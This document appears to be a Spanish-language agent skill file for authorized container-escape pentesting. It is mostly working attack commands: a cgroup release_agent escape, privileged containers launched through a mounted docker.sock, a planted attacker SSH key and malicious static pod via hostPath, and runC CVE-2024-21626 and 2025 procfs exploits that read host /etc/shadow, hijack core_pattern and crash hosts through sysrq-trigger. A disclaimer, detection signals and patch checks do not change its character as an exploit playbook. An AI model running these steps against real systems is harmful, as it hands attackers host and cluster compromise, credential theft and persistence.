---
name: escape-de-contenedores-al-host
description: >-
  Explota pods privilegiados, montajes de host, CVEs de runC y sockets de Docker expuestos para escapar de
  un contenedor y alcanzar el host subyacente durante una evaluación autorizada de seguridad de
  contenedores. Úsalo al ejecutar una prueba aprobada de escape, demostrar el impacto real de una
  carga de trabajo privilegiada o con hostPath, o validar que las mitigaciones de escape realmente funcionen.
  Palabras clave: escape de contenedor, privilegiado, hostPath, docker.sock, runC CVE-2019-5736,
  CVE-2024-21626, release_agent, nsenter. No usar para detección defensiva de estas
  técnicas — usa detecting-container-escape-attempts.
domain: ciberseguridad
subdomain: seguridad-de-contenedores
tags:
- escape-de-contenedores
- contenedor-privilegiado
- runc-cve
- socket-docker
- montaje-host
- kubernetes
- escalada-de-privilegios
- breakout
nist_csf:
- PR.PS-01
mitre_attack:
- T1611
---
# Escape de Contenedores al Host

> **Aviso Legal:** Esta habilidad es únicamente para pruebas de seguridad autorizadas y fines educativos. El escape de contenedores otorga el compromiso total del host. Ejecuta estas técnicas únicamente contra sistemas que poseas o para los cuales tengas autorización explícita por escrito. El uso no autorizado es ilegal y puede violar leyes de fraude informático.

## Visión General

El escape de contenedores (MITRE ATT&CK T1611, Escape to Host) es el acto de romper el límite de aislamiento entre un contenedor y el sistema operativo del host, otorgando a un atacante ejecución de código en el espacio de nombres del host — y, en Kubernetes, con frecuencia una ruta hacia todo el nodo y luego el clúster. Los contenedores comparten el kernel del host y dependen de namespaces, cgroups, capabilities, seccomp y LSM (AppArmor/SELinux) para el aislamiento. Cuando cualquiera de estos controles se debilita (un contenedor `--privileged`, un socket de Docker montado, un montaje `hostPath` de `/`, capacidades excesivas de Linux como `CAP_SYS_ADMIN`) o cuando un runtime contiene una vulnerabilidad, ese límite colapsa.

Esta habilidad cubre las cuatro primitivas de escape reales de mayor impacto observadas por Sysdig, Unit 42 y los mantenedores de runC:

1. **Escapes por mala configuración** — contenedores privilegiados, `CAP_SYS_ADMIN`, namespaces PID/IPC/Network del host y montajes `hostPath`.
2. **Socket de Docker expuesto** (`/var/run/docker.sock`) — montar el socket del demonio dentro de un contenedor entrega a un atacante privilegios root en el host mediante un nuevo contenedor privilegiado.
3. **La fuga de descriptor de archivo "Leaky Vessels" de runC, CVE-2024-21626** — runC filtra un descriptor de archivo interno (`/proc/self/fd/7`/`8`) que referencia el sistema de archivos del host antes de `pivot_root`; establecer el directorio de trabajo del contenedor en ese fd aterriza el proceso en el host. Corregido en runC 1.1.12 (containerd 1.6.28/1.7.13, Docker 25.0.2).
4. **La familia de redirección de escritura procfs de runC de noviembre de 2025 — CVE-2025-31133, CVE-2025-52565, CVE-2025-52881** — abuso de carrera/symlink de los montajes bind de `/dev/null`, `/dev/console` y otros realizados *antes* de que runC aplique `maskedPaths`/`readonlyPaths`, permitiendo acceso de lectura-escritura a entradas `/proc` (p. ej., `/proc/sysrq-trigger`, `core_pattern`) y redirección arbitraria de escritura. Corregido en runC 1.2.8, 1.3.3 y 1.4.0-rc.3.

Fuentes: Aviso "Leaky Vessels" de Palo Alto Networks; Sysdig "New runc vulnerabilities allow container escape" (2025); avisos de seguridad opencontainers/runc GHSA-cgrx-mc8f-2prm y GHSA-9493-h29p-rfm2; investigación de escape de contenedores de Unit 42.

## Cuándo Usar

- Durante una prueba de penetración autorizada de contenedores o Kubernetes tras obtener ejecución inicial de código dentro de un contenedor o pod
- Al validar que las defensas en tiempo de ejecución (Falco, seccomp, AppArmor) detecten o bloqueen intentos de escape
- Al evaluar el radio de impacto de un microservicio comprometido
- Al verificar niveles de parches de runC/containerd/Docker frente a los CVE anteriores

## Requisitos Previos

- Autorización (reglas de enfrentamiento firmadas) que cubra el compromiso del host/nodo
- Un punto de apoyo: una shell dentro de un contenedor objetivo
- Utilidades de reconocimiento dentro del contenedor o preparadas:
  ```bash
  # deepce - Docker enumeration and escape
  git clone https://github.com/stealthcopter/deepce.git
  # amicontained - container introspection (capabilities, seccomp, namespaces)
  curl -L https://github.com/genuinetools/amicontained/releases/download/v0.4.9/amicontained-linux-amd64 -o amicontained
  chmod +x amicontained
  # CDK - zero-dependency K8s/container pentest toolkit
  curl -L https://github.com/cdk-team/CDK/releases/latest/download/cdk_linux_amd64 -o cdk
  chmod +x cdk
  ```
- Un clúster/host de laboratorio del cual tengas permiso para escapar (p. ej., kind, minikube o una VM dedicada)

## Objetivos

- Enumerar la postura de privilegios del contenedor (capacidades, namespaces, montajes, seccomp)
- Identificar qué primitiva de escape está disponible
- Ejecutar un escape al host y demostrar ejecución de código a nivel de host
- Capturar evidencia (hostname del host, acceso a `/etc/shadow` del host o escritura de archivo en el host)
- Documentar la mala configuración raíz o versión vulnerable del runtime para remediación

## Mapeo MITRE ATT&CK

| ID Técnica | Nombre | Táctica |
|------------|--------|---------|
| T1611 | Escape to Host | Escalada de Privilegios |
| T1610 | Deploy Container | Evasión de Defensas / Ejecución |
| T1613 | Container and Resource Discovery | Descubrimiento |
| T1068 | Exploitation for Privilege Escalation | Escalada de Privilegios |

## Flujo de Trabajo

### Paso 1: Enumerar el Entorno del Contenedor

Determina nivel de privilegios, capacidades, namespaces y rutas montadas del host.

```bash
# Quick capability + namespace + seccomp introspection
./amicontained

# Are we privileged? CapEff ending in ...ffffffff is "all caps"
grep CapEff /proc/self/status
capsh --decode=$(grep CapEff /proc/self/status | awk '{print $2}')

# Host filesystem or docker socket mounted in?
mount | grep -E 'docker.sock|hostPath|/host'
ls -la /var/run/docker.sock 2>/dev/null
findmnt -o TARGET,SOURCE,FSTYPE,OPTIONS

# Sharing host namespaces? (host PID = can see host processes)
ps aux | head        # if you see systemd/host pids, hostPID:true
ls -la /proc/1/root  # if readable as host root, namespace is shared

# Automated enumeration
./deepce.sh
./cdk evaluate
```

### Paso 2: Escape mediante Contenedor Privilegiado (`cgroup release_agent`)

Un contenedor `--privileged` (o uno con `CAP_SYS_ADMIN`) puede montar una jerarquía cgroup y abusar de `release_agent` para ejecutar un comando en el host cuando sale el último proceso en un cgroup.

```bash
# Confirm we can mount (CAP_SYS_ADMIN present)
# Create a cgroup mount and enable release_agent notification
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null || \
  mount -t cgroup -o memory cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release

# Find the container rootfs path on the host
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab | head -1)
echo "$host_path/cmd" > /tmp/cgrp/release_agent

# Payload that runs on the HOST
cat > /cmd <<'EOF'
#!/bin/sh
ps aux > /output
hostname >> /output
cat /etc/shadow >> /output
EOF
chmod +x /cmd

# Trigger: spawn and immediately exit a process in the cgroup
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
cat /output   # host process list / shadow proves escape
```

### Paso 3: Escape mediante Socket de Docker Montado

Si `/var/run/docker.sock` está montado con bind dentro del contenedor, controlas el demonio Docker del host y puedes lanzar un nuevo contenedor que monte la raíz del host.

```bash
# Confirm reachability
docker -H unix:///var/run/docker.sock version 2>/dev/null || \
  curl -s --unix-socket /var/run/docker.sock http://localhost/version

# Launch a privileged container mounting host / and chroot into it
docker -H unix:///var/run/docker.sock run -it --rm \
  --privileged --net=host --pid=host \
  -v /:/host alpine chroot /host sh

# Pure-curl variant (no docker CLI in container):
curl -s -XPOST --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh","-c","cat /host/etc/shadow"],
       "Binds":["/:/host"],"Privileged":true}' \
  http://localhost/containers/create?name=esc
curl -s -XPOST --unix-socket /var/run/docker.sock http://localhost/containers/esc/start
```

### Paso 4: Escape mediante Montaje `hostPath` (Kubernetes)

Un pod con un volumen `hostPath` de `/` (o un directorio sensible del host) permite leer/escribir archivos del host directamente — p. ej., agregar una clave SSH root o un manifiesto de pod estático privilegiado.

```bash
# If /host is the hostPath mount of node root:
ls /host
# Persist: add an attacker key for node root login
mkdir -p /host/root/.ssh
echo "ssh-ed25519 AAAA... attacker@kali" >> /host/root/.ssh/authorized_keys

# Or write a privileged static pod manifest that kubelet will auto-run as root
cat > /host/etc/kubernetes/manifests/pwn.yaml <<'EOF'
apiVersion: v1
kind: Pod
metadata: {name: pwn, namespace: kube-system}
spec:
  hostPID: true
  containers:
  - name: pwn
    image: alpine
    command: ["/bin/sh","-c","sleep 1d"]
    securityContext: {privileged: true}
    volumeMounts: [{name: host, mountPath: /host}]
  volumes: [{name: host, hostPath: {path: /}}]
EOF
```

### Paso 5: Explotar runC CVE-2024-21626 (fuga de fd Leaky Vessels)

Si el runtime es runC <= 1.1.11, se puede usar el fd filtrado del host-cwd. Con control de `docker build`/`docker run`, establece el directorio de trabajo en `/proc/self/fd/<N>` (comúnmente 7 u 8).

```bash
# Detect vulnerable runtime version (host or via runc binary in image)
runc --version          # vulnerable: 1.0.0-rc93 .. 1.1.11
docker info --format '{{.DefaultRuntime}}'

# Proof-of-concept via a malicious image WORKDIR (run-time variant)
cat > Dockerfile <<'EOF'
FROM alpine
# fd 7/8 leaked by runc references the HOST cwd before pivot_root
WORKDIR /proc/self/fd/8
RUN ["/bin/sh","-c","cd ../../../../ ; cat etc/shadow ; cat etc/hostname"]
EOF
docker build --no-cache -t leaky .

# Run-time variant: the container lands in a host directory
docker run --rm --workdir /proc/self/fd/8 alpine \
  sh -c 'cd ../../../.. && cat etc/shadow'
# Reference PoC: github.com/strikoder/cve-2024-21626-runc-1.1.11-escape
```

### Paso 6: Explotar la Familia de Redirección de Escritura procfs de runC 2025

Para runC <= 1.2.7 / 1.3.2 / 1.4.0-rc.2, CVE-2025-31133/52565/52881 abusan de una condición de carrera entre el montaje bind de `/dev/null`/`/dev/console` y la aplicación de `maskedPaths`, reemplazando el destino del montaje con un enlace simbólico para que una entrada `/proc` del host sea escribible. Escribir en `core_pattern` o `/proc/sysrq-trigger` produce ejecución de código en el host.

```bash
# Confirm vulnerable runtime
runc --version   # vulnerable: <= 1.2.7, 1.3.2, 1.4.0-rc.2

# Conceptual exploitation flow (use maintainers' PoC in a lab):
#  1. Start a container that, during init, swaps the /dev/console (or a
#     custom device) bind-mount target for a symlink to /proc/sysrq-trigger.
#  2. Win the race so runc bind-mounts it read-write before maskedPaths apply.
#  3. Redirect a write to host procfs:
echo c > /proc/sysrq-trigger     # would crash host (DoS) - demonstrates RW
#  4. For code exec, redirect the write to /proc/sys/kernel/core_pattern:
echo '|/bin/sh -c "id>/host_pwn"' > /proc/sys/kernel/core_pattern
#     then trigger a core dump in any host-visible process.
# Advisories: GHSA-cgrx-mc8f-2prm, GHSA-9493-h29p-rfm2
```

### Paso 7: Validar el Estado Parcheado y Documentar Remediación

```bash
# Verify runtimes are patched
runc --version              # want >= 1.2.8 / 1.3.3 / 1.4.0-rc.3 (and != vuln 1.1.x)
docker version --format '{{.Server.Version}}'   # >= 25.0.2 for CVE-2024-21626
containerd --version        # >= 1.6.28 / 1.7.13

# Confirm hardening for misconfig escapes
docker inspect <ctr> --format '{{.HostConfig.Privileged}}'   # want false
kubectl get pod <pod> -o jsonpath='{.spec.containers[*].securityContext}'
```

## Herramientas y Recursos

| Herramienta | Propósito | Fuente |
|-------------|-----------|--------|
| amicontained | Introspección de capacidades/namespaces/seccomp | https://github.com/genuinetools/amicontained |
| deepce | Automatización de enumeración y escape Docker | https://github.com/stealthcopter/deepce |
| CDK | Toolkit de pentest para contenedores/K8s | https://github.com/cdk-team/CDK |
| runc PoC (CVE-2024-21626) | Exploit de referencia Leaky Vessels | https://github.com/strikoder/cve-2024-21626-runc-1.1.11-escape |
| Aviso Sysdig runc 2025 | Análisis CVE-2025-31133/52565/52881 | https://www.sysdig.com/blog/runc-container-escape-vulnerabilities |
| Palo Alto Leaky Vessels | Análisis profundo de CVE-2024-21626 | https://www.paloaltonetworks.com/blog/cloud-security/leaky-vessels-vulnerabilities-container-escape/ |

## Referencia de Primitivas de Escape

| Primitiva | Causa Raíz | Señal de Detección |
|-----------|------------|--------------------|
| Contenedor privilegiado | `--privileged` / `CAP_SYS_ADMIN` | `mount` de cgroup, escritura en `release_agent` |
| Montaje socket Docker | `/var/run/docker.sock` montado con bind | Llamada a la API del demonio desde un contenedor |
| Montaje `hostPath /` | El pod monta la raíz del nodo | Escritura en `/host/etc/kubernetes/manifests` |
| CVE-2024-21626 | Fuga de fd en runC antes de `pivot_root` | `WORKDIR`/cwd `=/proc/self/fd/N` |
| CVE-2025-31133/52565/52881 | Redirección de escritura procfs por carrera en montaje | Montaje RW de `/dev/console`, escritura en `/proc/sysrq-trigger` |

## Criterios de Validación

- [ ] Postura de privilegios del contenedor enumerada (caps, namespaces, montajes, seccomp)
- [ ] Primitiva de escape disponible correctamente identificada
- [ ] Ejecución de código a nivel de host demostrada (hostname del host / `/etc/shadow` / escritura de archivo capturada)
- [ ] Mala configuración raíz o versión vulnerable del runtime registrada
- [ ] Versiones de runC/containerd/Docker verificadas frente a líneas base de parches CVE
- [ ] Guía de remediación (quitar privilegios, eliminar montaje de socket, parchear runtime) documentada
- [ ] Todas las acciones permanecieron dentro del alcance autorizado
